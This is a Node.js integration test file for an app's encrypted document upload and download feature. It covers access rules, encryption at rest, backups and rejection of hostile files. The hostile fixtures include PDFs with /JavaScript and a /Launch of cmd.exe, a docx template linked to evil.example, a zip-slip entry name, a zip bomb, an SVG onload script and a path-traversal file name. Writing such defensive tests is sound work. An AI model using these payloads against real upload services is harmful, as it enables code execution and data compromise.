'use strict';
// Issue #72 (part 3) — REAL secure documents (upload + download) over the private TEST server (real TLS, real session cookies, real binary HTTP download). SYNTHETIC DATA ONLY.
// Proves: reports.generate / reports.fullExport / reports.download produce real PDF + XLSX bytes, stored encrypted at rest, delivered with safe headers,
// and the engine's course/team scope + owner-or-admin + viewer-denied rules hold on the download path. Nothing here is mocked.
const https = require('https'), fs = require('fs'), path = require('path'), zlib = require('zlib'), assert = require('assert/strict');
const ts = require('../backend_next/test_server.js');
const DIR = '/tmp/maslul_documents_' + process.pid, PORT = 22000 + (process.pid % 900), ORIGIN = 'https://localhost:' + PORT;
let pass = 0, fail = 0; const T = async (n, f) => { try { await f(); pass++; console.log('PASS', n); } catch (e) { fail++; console.log('FAIL', n, '\n   ', String(e.stack || e.message).split('\n').slice(0, 3).join('\n    ')); } };
function client() {
  const jar = {};
  const f = (m, p, b, hdr) => new Promise(res => {
    const h = Object.assign({ origin: ORIGIN }, b ? { 'content-type': 'application/json' } : {}, hdr || {}); if (jar.c) h.cookie = jar.c; if (jar.csrf && m !== 'GET') h['x-csrf-token'] = jar.csrf;
    const q = https.request({ host: '127.0.0.1', port: PORT, path: p, method: m, rejectUnauthorized: false, headers: h }, rs => { const ch = []; rs.on('data', c => ch.push(c)); rs.on('end', () => {
      const buf = Buffer.concat(ch); let j = null; if (/json/.test(rs.headers['content-type'] || '')) { try { j = JSON.parse(buf.toString('utf8')); } catch (e) { j = {}; } }
      if (rs.headers['set-cookie']) jar.c = rs.headers['set-cookie'][0].split(';')[0]; if (j && j.csrf) jar.csrf = j.csrf; res({ status: rs.statusCode, headers: rs.headers, buf, json: j || {} }); }); });
    q.on('error', e => res({ status: 0, headers: {}, buf: Buffer.alloc(0), json: { ok: false, code: 'NET', message: e.message } })); q.end(b ? JSON.stringify(b) : undefined);
  });
  f.api = async (method, args) => (await f('POST', '/api', { method, args: args || {} })).json; f.login = (phone, pin) => f('POST', '/auth/login', { phone, pin }); f.get = (p) => f('GET', p); return f;
}

const crypto = require('crypto'), EF = require('../backend_next/export_formats'), guard = require('../backend_next/content_guard');
const sha = b => crypto.createHash('sha256').update(b).digest('hex');
// ---- real fixtures (valid files) and hostile variants ----
const pngOf = (extra) => { const chunk = (t, d) => { const b = Buffer.alloc(12 + d.length); b.writeUInt32BE(d.length, 0); b.write(t, 4, 'latin1'); d.copy(b, 8); b.writeUInt32BE(zlib.crc32(b.subarray(4, 8 + d.length)) >>> 0, 8 + d.length); return b; }, ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(1, 0); ihdr.writeUInt32BE(1, 4); ihdr[8] = 8; ihdr[9] = 2; return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', zlib.deflateSync(Buffer.from([0, 255, 0, 0]))), chunk('IEND', Buffer.alloc(0))].concat(extra || [])); };
const jpgOf = (tail) => Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(200, 7), Buffer.from([0xff, 0xd9]), tail || Buffer.alloc(0)]);
const pdfOf = () => EF.pdfFromHtml('<h1>מסמך בדיקה סינתטי</h1><p>טקסט</p>');
const zipOf = (entries) => EF.zip(entries.map(([name, data]) => ({ name, data: Buffer.isBuffer(data) ? data : Buffer.from(data) })));
const CT = '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>', RELS = '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>';
const docxOf = (more) => zipOf([['[Content_Types].xml', CT], ['_rels/.rels', RELS], ['word/document.xml', '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>סינתטי</w:t></w:r></w:p></w:body></w:document>']].concat(more || []));
const xlsxOf = () => EF.xlsxFromModel({ sheets: [{ name: 'דף', header: ['א', 'ב'], rows: [['1', '2']] }] });
(async () => {
  fs.rmSync(DIR, { recursive: true, force: true }); const PUB = path.join(DIR, 'pub'); fs.mkdirSync(PUB, { recursive: true }); fs.writeFileSync(path.join(PUB, 'index.html'), '<!doctype html><title>api-only test</title>');
  const START = { publicDir: PUB, authOpts: { cfg: { ipMax: 5000 } }, dir: DIR, port: PORT, origin: ORIGIN };
  let s = await ts.start(Object.assign({ seedAdmin: { fullName: 'מנהל בדיקות', phone: '0500000001', pin: '4826' } }, START));
  const A = client(), C = client(), C2 = client(), V = client(); let cid, org, t1, t2, all, mine, foreign;
  await A.login('0500000001', '4826'); cid = (await A.api('courses.list')).data[0].id; org = (await A.api('courses.org', { courseId: cid })).data; t1 = org.teams[0]; t2 = org.teams[1]; all = (await A.api('soldiers.list', { courseId: cid, opts: {} })).data; mine = all.find(x => x.team_id === t1.id); foreign = all.find(x => x.team_id === t2.id);
  for (const [c, n, p, pin] of [[C, 'מפקד צוות 1', '0500000002', '7391'], [V, 'צופה בלבד', '0500000003', '5173'], [C2, 'מפקד צוות 2', '0500000004', '6284']]) await c('POST', '/auth/register', { fullName: n, phone: p, pin });
  const pend = (await A('GET', '/admin/pending')).json.pending, by = n => pend.find(x => x.phone.endsWith(n)).id;
  await A('POST', '/admin/approve', { requestId: by('0002'), grant: { role: 'commander', courseIds: [cid], unitIds: [], scope: { type: 'team', id: t1.id } } }); await A('POST', '/admin/approve', { requestId: by('0003'), grant: { role: 'viewer', courseIds: [cid], unitIds: [] } }); await A('POST', '/admin/approve', { requestId: by('0004'), grant: { role: 'commander', courseIds: [cid], unitIds: [], scope: { type: 'team', id: t2.id } } });
  await C.login('0500000002', '7391'); await V.login('0500000003', '5173'); await C2.login('0500000004', '6284');
  const FD = path.join(DIR, 'files'), up = (who, name, buf, extra) => who.api('docs.upload', { courseId: cid, data: Object.assign({ soldier_id: mine.id, document_type: 'מסמך בדיקה', file_name: name, content_base64: buf.toString('base64') }, extra || {}) }), dl = (who, id) => who.get('/api/download/document/' + id), D = {}, orig = {};
  const fixtures = { pdf: ['scan.pdf', pdfOf()], png: ['photo.png', pngOf()], jpg: ['photo.jpg', jpgOf()], docx: ['letter.docx', docxOf()], xlsx: ['sheet.xlsx', xlsxOf()] };
  await T('admin uploads all 5 allowed types (real files) for a trainee; metadata only in the response; each downloads BYTE-IDENTICAL with safe headers', async () => {
    for (const [k, [name, buf]] of Object.entries(fixtures)) { const r = await up(A, name, buf); assert.ok(r.ok, k + ' ' + JSON.stringify(r)); D[k] = r.data.id; orig[k] = sha(buf); assert.ok(!/f_[0-9a-f]{32}|drive|\/tmp/i.test(JSON.stringify(r)), 'no storage id / path in response');
      const d = await dl(A, D[k]); assert.equal(d.status, 200, k); assert.equal(sha(d.buf), orig[k], k + ' byte-identical'); assert.ok(new RegExp('^attachment; filename="maslul-doc-[A-Za-z0-9-]+\\.' + (k === 'jpg' ? 'jpg' : k) + '"; filename\\*=UTF-8\'\'maslul-doc-').test(d.headers['content-disposition']), d.headers['content-disposition']); assert.equal(d.headers['x-content-type-options'], 'nosniff'); assert.equal(d.headers['cache-control'], 'no-store'); assert.ok(/sandbox/.test(d.headers['content-security-policy'])); assert.equal(Number(d.headers['content-length']), buf.length); }
    assert.equal((await dl(A, D.pdf)).headers['content-type'], 'application/pdf'); assert.equal((await dl(A, D.png)).headers['content-type'], 'image/png'); });
  await T('commander (team 1): uploads for an own-team trainee, downloads OWN file; cannot upload for a foreign-team trainee, without a trainee, or to a foreign/unknown course', async () => {
    const f = fixtures.pdf, r = await up(C, 'mine.pdf', f[1]); assert.ok(r.ok, JSON.stringify(r)); D.cmd = r.data.id; assert.equal(sha((await dl(C, D.cmd)).buf), orig.pdf);
    for (const [extra, why] of [[{ soldier_id: foreign.id }, 'foreign-team trainee'], [{ soldier_id: '' }, 'no trainee (general doc is admin-only)']]) { const x = await up(C, 'x.pdf', f[1], extra); assert.equal(x.ok, false, why); }
    const fc = await C.api('docs.upload', { courseId: 'id-999999', data: { soldier_id: mine.id, document_type: 't', file_name: 'x.pdf', content_base64: f[1].toString('base64') } }); assert.equal(fc.ok, false); assert.equal(fc.code, 'FORBIDDEN'); });
  await T('download authorization: commander cannot open the ADMIN\'s file; commander 2 (other team) cannot open anyone\'s; admin opens all; refusals carry no bytes and look like "not found"', async () => {
    for (const id of [D.pdf, D.docx]) { const r = await dl(C, id); assert.ok(r.status === 403 || r.status === 404, 'cmd→admin doc ' + r.status); assert.equal(r.json.ok, false); assert.ok(r.buf.length < 400); }
    for (const id of [D.pdf, D.cmd]) { const r = await dl(C2, id); assert.ok(r.status === 403 || r.status === 404); assert.equal(r.json.ok, false); assert.ok(r.buf.length < 400 && !/^%PDF/.test(r.buf.toString('latin1', 0, 5))); }
    for (const id of Object.values(D)) assert.equal((await dl(A, id)).status, 200); const unknown = await dl(C2, '00000000-0000-4000-8000-000000000000'); assert.equal(unknown.status, 404); });
  await T('viewer: cannot upload (no row, no file) and cannot download any document; list shows no file name / no content', async () => {
    const files = fs.readdirSync(FD).length, before = (await A.api('docs.list', { courseId: cid })).data.length; const r = await up(V, 'v.pdf', fixtures.pdf[1]); assert.equal(r.ok, false); assert.equal(r.code, 'FORBIDDEN'); assert.equal(fs.readdirSync(FD).length, files); assert.equal((await A.api('docs.list', { courseId: cid })).data.length, before);
    for (const id of Object.values(D)) { const d = await dl(V, id); assert.ok(d.status === 403 || d.status === 404); assert.ok(d.buf.length < 400); } const l = await V.api('docs.list', { courseId: cid }); if (l.ok) for (const x of l.data) { assert.ok(!x.file_name && !x.content_base64, 'viewer sees metadata only'); } });
  await T('anonymous: 401; malformed / traversal-looking ids refused; POST to the download path never returns a file; reports and documents are separate namespaces', async () => {
    assert.equal((await client().get('/api/download/document/' + D.pdf)).status, 401); for (const id of ['..%2f..%2fsecrets.json', 'a', '%00', 'x'.repeat(200), 'f_' + '0'.repeat(32)]) { const r = await A.get('/api/download/document/' + id); assert.ok(r.status === 404 || r.status === 400, id + ' ' + r.status); assert.ok(!/^(%PDF|PK)/.test(r.buf.toString('latin1', 0, 4))); }
    assert.notEqual((await A('POST', '/api/download/document/' + D.pdf, {})).status, 200); assert.equal((await A.get('/api/download/report/' + D.pdf)).status, 404, 'a document id is not a report'); const g = await A.api('reports.generate', { courseId: cid, spec: {}, format: 'pdf' }); assert.ok(g.ok); assert.equal((await A.get('/api/download/document/' + g.data.id)).status, 404, 'a report id is not a document'); });
  // ---------- hostile content ----------
  const pdfOk = pdfOf(), bad = {
    'exe renamed .pdf (MZ header)': ['report.pdf', Buffer.concat([Buffer.from('MZ'), Buffer.alloc(300, 1)])], 'PDF with /JavaScript': ['js.pdf', Buffer.concat([pdfOk, Buffer.from('\n1 0 obj << /S /JavaScript /JS (app.alert(1)) >>\n')])], 'PDF with /Launch': ['l.pdf', Buffer.concat([pdfOk, Buffer.from('\n<< /Type /Action /S /Launch /F (cmd.exe) >>\n')])], 'PDF with /OpenAction': ['oa.pdf', Buffer.concat([pdfOk, Buffer.from('\n<< /OpenAction 5 0 R >>\n')])], 'PDF with /EmbeddedFile': ['ef.pdf', Buffer.concat([pdfOk, Buffer.from('\n<< /Type /EmbeddedFile >>\n')])],
    'PNG with trailing payload': ['t.png', pngOf([Buffer.from('MZ-payload')])], 'PNG with bad CRC': ['c.png', (() => { const b = pngOf(); b[b.length - 20] ^= 0xff; return b; })()], 'JPEG with trailing payload': ['t.jpg', jpgOf(Buffer.from('<script>alert(1)</script>'))], 'JPEG that is really HTML': ['h.jpg', Buffer.concat([Buffer.from([0xff, 0xd8, 0xff]), Buffer.from('<html><script>alert(1)</script></html>'.repeat(5))])],
    'docx with macro (vbaProject.bin)': ['m.docx', docxOf([['word/vbaProject.bin', 'x'.repeat(50)]])], 'docx with embedded exe': ['e.docx', docxOf([['word/embeddings/payload.exe', 'MZ']])], 'docx with external relationship': ['x.docx', docxOf([['word/_rels/document.xml.rels', '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>']])],
    'docx zip-slip entry name': ['z.docx', docxOf([['../../evil.xml', 'x']])], 'docx that is really an xlsx': ['w.docx', xlsxOf()], 'xlsx that is really a docx': ['w.xlsx', docxOf()], 'zip bomb (70 MB of zeros, tiny archive)': ['b.docx', docxOf([['word/big.xml', Buffer.alloc(70 * 1024 * 1024)]])], 'plain zip with .xlsx name': ['p.xlsx', zipOf([['hello.txt', 'hi']])],
    'unsupported extension .exe': ['setup.exe', Buffer.from('MZ' + 'x'.repeat(100))], 'double extension .pdf.exe': ['invoice.pdf.exe', pdfOk], '.docm macro-enabled': ['m.docm', docxOf()], '.html': ['p.html', Buffer.from('<html>')], '.svg': ['p.svg', Buffer.from('<svg onload=alert(1)>')], 'empty file': ['e.pdf', Buffer.alloc(0)], 'tiny file': ['t.pdf', Buffer.from('%P')] };
  await T('hostile / invalid uploads are ALL refused (no row, no file on disk): ' + Object.keys(bad).length + ' cases', async () => {
    const files = fs.readdirSync(FD).length, rows = (await A.api('docs.list', { courseId: cid })).data.length; const out = []; for (const [why, [name, buf]] of Object.entries(bad)) { const r = await up(A, name, buf); if (r.ok) out.push('ACCEPTED: ' + why); else assert.ok(['VALIDATION', 'NET'].includes(r.code), why + ' → ' + r.code); }
    assert.deepEqual(out, []); assert.equal(fs.readdirSync(FD).length, files, 'nothing stored'); assert.equal((await A.api('docs.list', { courseId: cid })).data.length, rows); });
  await T('oversize: just over 8 MB is refused by the engine; far over (13 MB request) is cut off at the gateway; both store nothing', async () => {
    const files = fs.readdirSync(FD).length, big = Buffer.concat([pdfOk, Buffer.alloc(8 * 1024 * 1024 + 100, 0x20)]); const r = await up(A, 'big.pdf', big); assert.equal(r.ok, false); assert.equal(r.code, 'VALIDATION'); const huge = await up(A, 'huge.pdf', Buffer.concat([pdfOk, Buffer.alloc(10 * 1024 * 1024, 0x20)])); assert.equal(huge.ok, false); assert.equal(fs.readdirSync(FD).length, files); assert.equal((await A.api('docs.list', { courseId: cid })).ok, true, 'server still healthy'); });
  await T('large unauthenticated bodies are still capped at 2 MB (the 12 MB allowance is only for session-bearing /api POSTs)', async () => { const r = await client()('POST', '/auth/login', { phone: '0500000001', pin: 'x'.repeat(3 * 1024 * 1024) }); assert.ok(r.status === 0 || r.status >= 400); assert.equal((await A.api('courses.list')).ok, true); });
  await T('file names: path tricks and bidi/control characters are neutralised in the stored name; the download header never carries user text', async () => {
    const r = await up(A, '../../etc/pass‮wd\u0000.pdf', pdfOk); assert.ok(r.ok, JSON.stringify(r)); const row = s.gw.state.engine.Documents.find(d => d.id === r.data.id); assert.ok(!/[\\/‮\u0000]/.test(row.file_name), row.file_name); const d = await dl(A, r.data.id); assert.ok(!/etc|pass|‮/.test(d.headers['content-disposition'])); });
  await T('storage quota: an upload that would exceed the per-installation document quota is refused', async () => { const row = s.gw.state.engine.Documents[0], keep = row.size_bytes; row.size_bytes = 300 * 1024 * 1024; const r = await up(A, 'q.pdf', pdfOk); row.size_bytes = keep; assert.equal(r.ok, false); assert.ok(/מכסת/.test(r.message), r.message); });
  await T('encrypted at rest: independently authenticate every file with AES-GCM; exact document bytes, wrong key and tamper rejected, random ids, 0600; audit', async () => {
    // A short magic substring can occur anywhere in uniformly random ciphertext.
    // Prove authenticated encryption directly, using the ephemeral SYNTHETIC test key
    // and an independent crypto reader, rather than scanning ciphertext for magic.
    const key = Buffer.from(crypto.hkdfSync('sha256', Buffer.from(JSON.parse(fs.readFileSync(path.join(DIR, 'secrets.json'), 'utf8')).storeKey, 'hex'), Buffer.from('maslul-file-store-v1'), Buffer.from('files'), 32));
    const decode = (raw, id, k) => {
      const d = crypto.createDecipheriv('aes-256-gcm', k, raw.subarray(0, 12));
      d.setAAD(Buffer.from(id)); d.setAuthTag(raw.subarray(12, 28));
      return Buffer.concat([d.update(raw.subarray(28)), d.final()]);
    };
    const expected = new Map(Object.entries(D).map(([kind, docId]) => [s.gw.state.engine.Documents.find(row => row.id === docId).drive_file_id, kind === 'cmd' ? orig.pdf : orig[kind]]));
    const names = fs.readdirSync(FD).filter(f => /\.enc$/.test(f));
    assert.ok(names.length >= 6);
    for (const f of names) {
      assert.match(f, /^f_[0-9a-f]{32}\.enc$/);
      const id = f.slice(0, -4), raw = fs.readFileSync(path.join(FD, f)), plain = decode(raw, id, key), ml = plain.readUInt32BE(0);
      assert.ok(ml > 0 && 4 + ml < plain.length);
      const meta = JSON.parse(plain.subarray(4, 4 + ml).toString('utf8')), bytes = plain.subarray(4 + ml);
      assert.equal(meta.size, bytes.length); assert.ok(!raw.includes(plain), 'complete plaintext must not appear on disk');
      if (expected.has(id)) { assert.equal(sha(bytes), expected.get(id)); expected.delete(id); }
      const wrong = Buffer.from(key); wrong[0] ^= 1;
      assert.throws(() => decode(raw, id, wrong), 'wrong key');
      const tampered = Buffer.from(raw); tampered[tampered.length - 1] ^= 1;
      assert.throws(() => decode(tampered, id, key), 'tampered ciphertext');
      assert.throws(() => decode(raw, id + 'x', key), 'wrong associated file id');
      if (process.platform !== 'win32') assert.equal(fs.statSync(path.join(FD, f)).mode & 0o777, 0o600);
    }
    assert.equal(expected.size, 0, 'every original document authenticated and byte-identical');
    const aud = (await A('GET', '/audit')).json.audit; assert.ok(aud.some(e => e.ev === 'document_download') && aud.some(e => e.ev === 'document_download_denied')); assert.ok(JSON.stringify(s.gw.state.engine.AuditLog).includes('DOC_UPLOAD')); assert.ok(JSON.stringify(s.gw.state.engine.AuditLog).includes('DOC_READ')); });
  await T('documents are part of backups: back up, DELETE a stored document file, restore → the document is back byte-identical (plan shows the missing file)', async () => {
    const b = await A.api('backup.create', { kind: 'manual' }); assert.ok(b.ok, JSON.stringify(b)); const row = s.gw.state.engine.Documents.find(d => d.id === D.docx); const lost = path.join(FD, row.drive_file_id + '.enc'); fs.unlinkSync(lost); assert.equal((await dl(A, D.docx)).status, 404);
    const p = await A.api('backup.plan', { id: b.data.id }); assert.ok(p.ok); assert.ok(p.data.files.missing >= 1); const r = await A.api('backup.restore', { id: b.data.id, data: { confirm: 'RESTORE', reason: 'שחזור מסמך שנמחק' } }); assert.ok(r.ok, JSON.stringify(r)); await A.login('0500000001', '4826'); const d = await dl(A, D.docx); assert.equal(d.status, 200); assert.equal(sha(d.buf), orig.docx); assert.equal(sha((await dl(A, D.pdf)).buf), orig.pdf); });
  await T('backup FAILS CLOSED when a stored document is corrupt or gone (no partial "full" backup); the earlier backup still restores it byte-identical', async () => {
    const good = (await A.api('backup.create', { kind: 'manual' })); assert.ok(good.ok, JSON.stringify(good)); const row = s.gw.state.engine.Documents.find(d => d.id === D.xlsx), p = path.join(FD, row.drive_file_id + '.enc'), bytes = fs.readFileSync(p); const okJobs = () => s.gw.state.engine.BackupJobs.filter(j => j.status === 'ok').length, n0 = okJobs();
    const bad = Buffer.from(bytes); bad[bad.length - 2] ^= 1; fs.writeFileSync(p, bad); let r = await A.api('backup.create', { kind: 'manual' }); assert.equal(r.ok, false); assert.ok(/לא נוצר גיבוי חלקי/.test(r.message), r.message); assert.equal(okJobs(), n0);
    fs.unlinkSync(p); r = await A.api('backup.create', { kind: 'manual' }); assert.equal(r.ok, false); assert.ok(/חסרים באחסון/.test(r.message), r.message); assert.equal(okJobs(), n0);
    assert.ok((await A.api('backup.plan', { id: good.data.id })).ok); const rs = await A.api('backup.restore', { id: good.data.id, data: { confirm: 'RESTORE', reason: 'שחזור מסמך פגום' } }); assert.ok(rs.ok, JSON.stringify(rs)); await A.login('0500000001', '4826'); assert.equal(sha((await dl(A, D.xlsx)).buf), orig.xlsx); });
  await T('documents survive a server restart (decrypt after restart); commander still sees only own file', async () => { await s.close(); s = await ts.start(START); const A2 = client(), C3 = client(); await A2.login('0500000001', '4826'); await C3.login('0500000002', '7391'); assert.equal(sha((await dl(A2, D.xlsx)).buf), orig.xlsx); assert.equal(sha((await dl(C3, D.cmd)).buf), orig.pdf); assert.ok([403, 404].includes((await dl(C3, D.pdf)).status)); });
  await T('unit: content_guard accepts every valid fixture and rejects every hostile variant (independent of the HTTP path)', () => { for (const [k, [name, buf]] of Object.entries(fixtures)) assert.doesNotThrow(() => guard.inspect(name.split('.').pop(), buf), k); assert.throws(() => guard.inspect('pdf', Buffer.from('%PDF-1.4 /JS (x) %%EOF')), /פעיל/); assert.throws(() => guard.inspect('docx', Buffer.from('not a zip')), /ZIP|Office/); assert.throws(() => guard.inspect('exe', Buffer.from('x')), /נתמך/); });
  await s.close().catch(() => {}); fs.rmSync(DIR, { recursive: true, force: true }); console.log('\nTOTAL pass=' + pass + ' fail=' + fail); process.exit(fail ? 1 : 0);
})().catch(e => { console.error('FATAL', e); process.exit(1); });
